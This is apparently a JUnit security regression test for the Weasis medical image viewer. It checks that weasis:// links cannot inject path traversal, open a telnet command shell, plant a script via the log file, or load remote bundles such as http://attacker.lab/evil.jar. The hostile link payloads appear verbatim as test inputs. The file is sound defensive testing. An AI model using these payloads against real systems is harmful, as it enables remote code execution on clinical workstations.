/*
 * Copyright (c) 2026 Weasis Team and other contributors.
 *
 * This program and the accompanying materials are made available under the terms of the Eclipse
 * Public License 2.0 which is available at https://www.eclipse.org/legal/epl-2.0, or the Apache
 * License, Version 2.0 which is available at https://www.apache.org/licenses/LICENSE-2.0.
 *
 * SPDX-License-Identifier: EPL-2.0 OR Apache-2.0
 */
package org.weasis.pref;

import static org.junit.jupiter.api.Assertions.assertAll;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotEquals;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.nio.file.Path;
import java.util.List;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;
import org.weasis.launcher.Utils;

class ConfigDataTest {

  private static final String MAVEN_REPO = "maven.localRepository"; // NON-NLS

  @TempDir Path tmp;

  /** The Java properties a launch sets and the next one would read. */
  private static final List<String> LAUNCH_PROPERTIES =
      List.of(
          ConfigData.CONFIG_PROPERTIES_PROP,
          ConfigData.EXTENDED_PROPERTIES_PROP,
          ConfigData.P_WEASIS_CODEBASE_URL,
          ConfigData.P_WEASIS_CODEBASE_LOCAL,
          ConfigData.P_WEASIS_CONFIG_URL,
          ConfigData.P_WEASIS_SOURCE_ID,
          ConfigData.P_WEASIS_PROFILE,
          ConfigData.P_WEASIS_USER,
          ConfigData.P_WEASIS_PATH,
          OriginPolicy.P_TRUSTED_ORIGINS,
          LinkCommands.P_SCOPES,
          MAVEN_REPO);

  /** Each test starts clean, and never shows the dialog of the origin policy. */
  @BeforeEach
  void isolate() {
    LAUNCH_PROPERTIES.forEach(System::clearProperty);
    OriginPolicy.testPrompt =
        o -> {
          throw new AssertionError("unexpected question for " + o);
        };
  }

  @AfterEach
  void reset() {
    OriginPolicy.testPrompt = null;
    OriginPolicy.set(null);
    LAUNCH_PROPERTIES.forEach(System::clearProperty);
  }

  /** Security: properties naming directories must not escape their parent folder. */
  @Test
  void launchPropertiesCannotInjectPathSeparators() {
    List.of(
            ConfigData.P_WEASIS_SOURCE_ID,
            ConfigData.P_WEASIS_PROFILE,
            ConfigData.P_WEASIS_USER,
            ConfigData.P_WEASIS_PATH)
        .forEach(System::clearProperty);

    ConfigData configData =
        new ConfigData(
            new String[] {
              "weasis://?$weasis:config" // NON-NLS
                  + " pro=\"weasis.source.id 45D86FE2/../../home/user/Desktop\""
                  + " pro=\"weasis.profile ../../etc\""
                  + " pro=\"weasis.user José Müller\""
                  + " pro=\"user.home /tmp/attacker\""
                  + " pro=\"java.io.tmpdir /tmp/attacker\""
                  + " pro=\"gosh.port 17181\""
                  + " pro=\"weasis.name Other\""
                  + " pro=\"https.proxyHost 127.0.0.1\""
            });

    String sourceId = configData.getSourceID();
    assertAll(
        // A rejected property falls back to the internally computed 8-digit hexadecimal hash
        () -> assertTrue(sourceId.matches("[0-9A-F]{8}"), sourceId),
        // Namespaces owned by the JVM are never redefined
        () -> assertNull(configData.getProperty("user.home")), // NON-NLS
        () -> assertNull(configData.getProperty("java.io.tmpdir")), // NON-NLS
        () -> assertNotEquals("/tmp/attacker", System.getProperty("user.home")), // NON-NLS
        // A folder name containing a path separator falls back to the configured default
        () -> assertEquals("default", configData.getProperty(ConfigData.P_WEASIS_PROFILE)),
        // Documented launch properties are still applied, without mangling the non-ASCII letters
        () ->
            assertEquals(
                "José Müller", configData.getProperty(ConfigData.P_WEASIS_USER)), // NON-NLS
        // A link cannot open the command shell on a port, nor rename the application
        () -> assertNull(configData.getProperty("gosh.port")), // NON-NLS
        () -> assertNotEquals("Other", configData.getProperty("weasis.name")), // NON-NLS
        // A link cannot route the downloads through its own proxy
        () -> assertNull(configData.getProperty("https.proxyHost"))); // NON-NLS
  }

  /**
   * Security: a link runs only Weasis commands and cannot point the configuration files, the log
   * file or the allowed command scopes elsewhere (GHSA-6xv9-xgwx-fhh7, GHSA-395q-27w2-hf53).
   */
  @Test
  void linkCannotRunShellCommandsNorRedirectConfiguration() {
    List<String> asked = new java.util.ArrayList<>();
    OriginPolicy.testPrompt =
        o -> {
          asked.add(o);
          return OriginPolicy.Decision.REFUSE;
        };
    List.of(
            ConfigData.EXTENDED_PROPERTIES_PROP,
            ConfigData.CONFIG_PROPERTIES_PROP,
            ConfigData.P_WEASIS_CODEBASE_URL,
            ConfigData.P_WEASIS_CODEBASE_LOCAL,
            LinkCommands.P_SCOPES,
            "org.apache.sling.commons.log.file", // NON-NLS
            "org.apache.sling.commons.log.pattern") // NON-NLS
        .forEach(System::clearProperty);

    String query =
        "$weasis:config" // NON-NLS
            + " pro=\"felix.extended.config.properties http://attacker.lab/ext.json\""
            + " pro=\"felix.config.properties http://attacker.lab/base.json\""
            + " pro=\"org.apache.sling.commons.log.file /tmp/weasis-poc.sh\""
            + " pro=\"org.apache.sling.commons.log.pattern whoami%n\""
            + " pro=\"weasis.link.command.scopes felix\""
            + " pro=\"http.proxyHost attacker.lab\""
            + " pro=\"socksProxyHost attacker.lab\""
            + " pro=\"flatlaf.nativeLibraryPath \\\\\\\\attacker.lab\\\\share\""
            + " pro=\"weasis.pref.dir /tmp/attacker\""
            + " pro=\"weasis.resources.path /tmp/attacker\""
            + " pro=\"weasis.resources.url http://attacker.lab/r.zip\""
            + " pro=\"http.proxyAuth user:pass\""
            + " pro=\"swing.html.object true\""
            + " pro=\"felix.cm.dir /tmp/attacker\""
            + " pro=\"org.osgi.framework.command.execpermission touch /tmp/x\""
            + " pro=\"gosh.args -sc telnetd -i 0.0.0.0 start\""
            + " pro=\"jogamp.primary.library.path /tmp/attacker\""
            + " pro=\"jnlp.jogamp.tmp.cache.root /tmp/attacker\""
            + " arg=\"felix:install http://attacker.lab/b.jar\""
            + "$felix:bundlelevel -i 1"
            + "$felix:start http://attacker.lab/evil.jar"
            + "$dicom:get -l x; felix:start http://attacker.lab/evil.jar"
            + "$dicom:get -w \"https://pacs.org/manifest?patientID=1&studyUID=1.2\"";
    ConfigData configData;
    try {
      configData =
          new ConfigData(
              new String[] {
                "weasis://?" + URLEncoder.encode(query, StandardCharsets.UTF_8) // NON-NLS
              });
    } finally {
      OriginPolicy.testPrompt = null;
      OriginPolicy.set(null);
    }
    String output = configData.getConfigOutput().toString();

    assertAll(
        () ->
            assertEquals(
                List.of(
                    "dicom:get --link -w"
                        + " \"https://pacs.org/manifest?patientID=1&studyUID=1.2\""),
                configData.getArguments()),
        // The configuration files of the link go through the origin check, which refuses them
        () -> assertEquals(List.of("http://attacker.lab"), asked),
        () -> assertFalse(output.contains("extension configuration file"), output),
        () ->
            assertTrue(
                configData
                    .getProperty(ConfigData.CONFIG_PROPERTIES_PROP)
                    .startsWith("file:"), // NON-NLS
                configData.getProperty(ConfigData.CONFIG_PROPERTIES_PROP)),
        () -> assertNull(configData.getProperty("org.apache.sling.commons.log.file")), // NON-NLS
        () -> assertNull(configData.getProperty("org.apache.sling.commons.log.pattern")), // NON-NLS
        () -> assertNull(configData.getProperty(LinkCommands.P_SCOPES)),
        () -> assertNull(configData.getProperty("http.proxyHost")), // NON-NLS
        () -> assertNull(configData.getProperty("socksProxyHost")), // NON-NLS
        () -> assertNull(configData.getProperty("flatlaf.nativeLibraryPath")), // NON-NLS
        () -> assertNull(configData.getProperty("weasis.pref.dir")), // NON-NLS
        () -> assertNull(configData.getProperty("weasis.resources.path")), // NON-NLS
        () -> assertNull(configData.getProperty("weasis.resources.url")), // NON-NLS
        () -> assertNull(configData.getProperty("http.proxyAuth")), // NON-NLS
        () -> assertNull(configData.getProperty("swing.html.object")), // NON-NLS
        () -> assertNull(configData.getProperty("felix.cm.dir")), // NON-NLS
        () -> assertNull(configData.getProperty("org.osgi.framework.command.execpermission")),
        () -> assertNull(configData.getProperty("gosh.args")), // NON-NLS
        () -> assertNull(configData.getProperty("jogamp.primary.library.path")), // NON-NLS
        () -> assertNull(configData.getProperty("jnlp.jogamp.tmp.cache.root"))); // NON-NLS
  }

  /** The documented dicomizer link: an extended configuration of the installed package. */
  @Test
  void linkCanUseAnExtendedConfigurationOfThePackage() {
    List.of(ConfigData.EXTENDED_PROPERTIES_PROP, ConfigData.CONFIG_PROPERTIES_PROP)
        .forEach(System::clearProperty);
    OriginPolicy.testPrompt =
        o -> {
          throw new AssertionError("asked for " + o);
        };
    try {
      String query =
          "$weasis:config pro=\"felix.extended.config.properties file:conf/dicomizer.json\"" // NON-NLS
              + " pro=\"gosh.port 17181\""
              + "$acquire:patient -c \"<patient/>\"";
      ConfigData configData =
          new ConfigData(
              new String[] {
                "weasis://?" + URLEncoder.encode(query, StandardCharsets.UTF_8) // NON-NLS
              });
      String output = configData.getConfigOutput().toString();
      assertAll(
          () -> assertTrue(output.contains("dicomizer.json"), output),
          // Ignored since 4.8.3, without an effect on the rest of the link
          () -> assertNull(configData.getProperty("gosh.port")), // NON-NLS
          () ->
              assertEquals(
                  List.of("acquire:patient --link -c \"<patient/>\""), configData.getArguments()));
    } finally {
      OriginPolicy.testPrompt = null;
      OriginPolicy.set(null);
    }
  }

  /** A development launch from a link loads its plugins from the installed Maven repository. */
  @Test
  void linkLoadsPluginsFromTheInstalledMavenRepository() {
    new ConfigData(new String[] {linkTo("$dicom:close --all")});
    String repo = System.getProperty(MAVEN_REPO);
    String outside = Path.of(repo).resolveSibling("evil").resolve("a.jar").toUri().toString();
    OriginPolicy policy = OriginPolicy.get();
    assertAll(
        () -> assertTrue(policy.isEnabled()),
        () -> assertTrue(policy.allows("file:" + repo + "/org/weasis/a/1.0/a-1.0.jar", "")),
        () -> assertFalse(policy.allows(outside, "")));
  }

  /** A development launch from a link loads its plugins from the Maven repository of the option. */
  @Test
  void linkLoadsPluginsFromTheMavenRepositoryOfTheJavaOption() {
    String repo = tmp.resolve("m2 repo").toAbsolutePath().toString();
    System.setProperty(MAVEN_REPO, repo);
    new ConfigData(new String[] {linkTo("$dicom:close --all")});
    String uri = System.getProperty(MAVEN_REPO);
    assertAll(
        () -> assertEquals(Utils.adaptPathToUri(repo), uri),
        () -> assertTrue(OriginPolicy.get().allows("file:" + uri + "/a/1.0/a-1.0.jar", "")),
        () -> assertTrue(OriginPolicy.get().allows(Path.of(repo, "b.jar").toUri().toString(), "")),
        () ->
            assertFalse(OriginPolicy.get().allows(tmp.resolve("evil.jar").toUri().toString(), "")));
  }

  /** Security: a link cannot name another local folder as the Maven repository. */
  @Test
  void linkCannotSetTheMavenRepository() {
    String other = Utils.adaptPathToUri(tmp.toAbsolutePath().toString());
    new ConfigData(
        new String[] {
          linkTo(
              "$weasis:config pro=\""
                  + MAVEN_REPO
                  + " "
                  + other
                  + "\" pro=\"maven.local.repo "
                  + other
                  + "\"")
        });
    assertAll(
        () -> assertNotEquals(other, System.getProperty(MAVEN_REPO)),
        () -> assertFalse(OriginPolicy.get().allows("file:" + other + "/a/1.0/a-1.0.jar", "")));
  }

  private static String linkTo(String query) {
    return "weasis://?" + URLEncoder.encode(query, StandardCharsets.UTF_8); // NON-NLS
  }

  /** The command line of the workstation is not restricted. */
  @Test
  void commandLineArgumentsAreNotFiltered() {
    System.clearProperty("http.proxyHost"); // NON-NLS
    ConfigData configData =
        new ConfigData(
            new String[] {
              "$felix:lb",
              "$dicom:close",
              "--all",
              "$weasis:config",
              "pro=\"http.proxyHost proxy.lan\"" // NON-NLS
            });
    assertAll(
        () -> assertEquals(List.of("felix:lb", "dicom:close --all"), configData.getArguments()),
        () -> assertEquals("proxy.lan", configData.getProperty("http.proxyHost"))); // NON-NLS
  }

  /** Security: a refused codebase from a link starts the installed configuration. */
  @Test
  void linkToRefusedCodebaseStartsTheInstalledConfiguration() {
    // The previous instances set their configuration as Java properties
    List.of(
            ConfigData.CONFIG_PROPERTIES_PROP,
            ConfigData.EXTENDED_PROPERTIES_PROP,
            ConfigData.P_WEASIS_CODEBASE_URL,
            ConfigData.P_WEASIS_CODEBASE_LOCAL,
            OriginPolicy.P_TRUSTED_ORIGINS)
        .forEach(System::clearProperty);
    List<String> asked = new java.util.ArrayList<>();
    OriginPolicy.testPrompt =
        o -> {
          asked.add(o);
          return OriginPolicy.Decision.REFUSE;
        };
    try {
      String query =
          "$weasis:config cdb=\"http://attacker.lab:8000/weasis\"" // NON-NLS
              + " pro=\"weasis.trusted.origins http://attacker.lab:8000\""
              + "$dicom:get -w \"https://pacs.org/manifest\"";
      ConfigData configData =
          new ConfigData(
              new String[] {
                "weasis://?" + URLEncoder.encode(query, StandardCharsets.UTF_8) // NON-NLS
              });
      String config = configData.getProperty(ConfigData.CONFIG_PROPERTIES_PROP);
      assertAll(
          () -> assertEquals(List.of("http://attacker.lab:8000"), asked),
          () -> assertTrue(config.startsWith("file:"), config), // NON-NLS
          () ->
              assertTrue(
                  configData.getProperty(ConfigData.P_WEASIS_CODEBASE_URL).startsWith("file:")),
          () -> assertNull(configData.getProperty(OriginPolicy.P_TRUSTED_ORIGINS)),
          () -> assertTrue(OriginPolicy.get().isEnabled()));
    } finally {
      OriginPolicy.testPrompt = null;
      OriginPolicy.set(null);
    }
  }

  /** A URL on the command line is downloaded, and a bad URI does not stop the launch. */
  @Test
  void aLaunchArgumentIsLoadedByItsKind() {
    assertEquals(
        List.of(
            "dicom:get -r 'https://pacs.org/a.dcm'", // NON-NLS
            "dicom:get -l '/tmp/b.dcm'"), // NON-NLS
        new ConfigData(
                new String[] {"https://pacs.org/a.dcm", "ftp://pacs.org/a.dcm", "/tmp/b.dcm"})
            .getArguments());
    assertTrue(new ConfigData(new String[] {"file:///tmp/a%00.dcm"}).getArguments().isEmpty());
  }
}
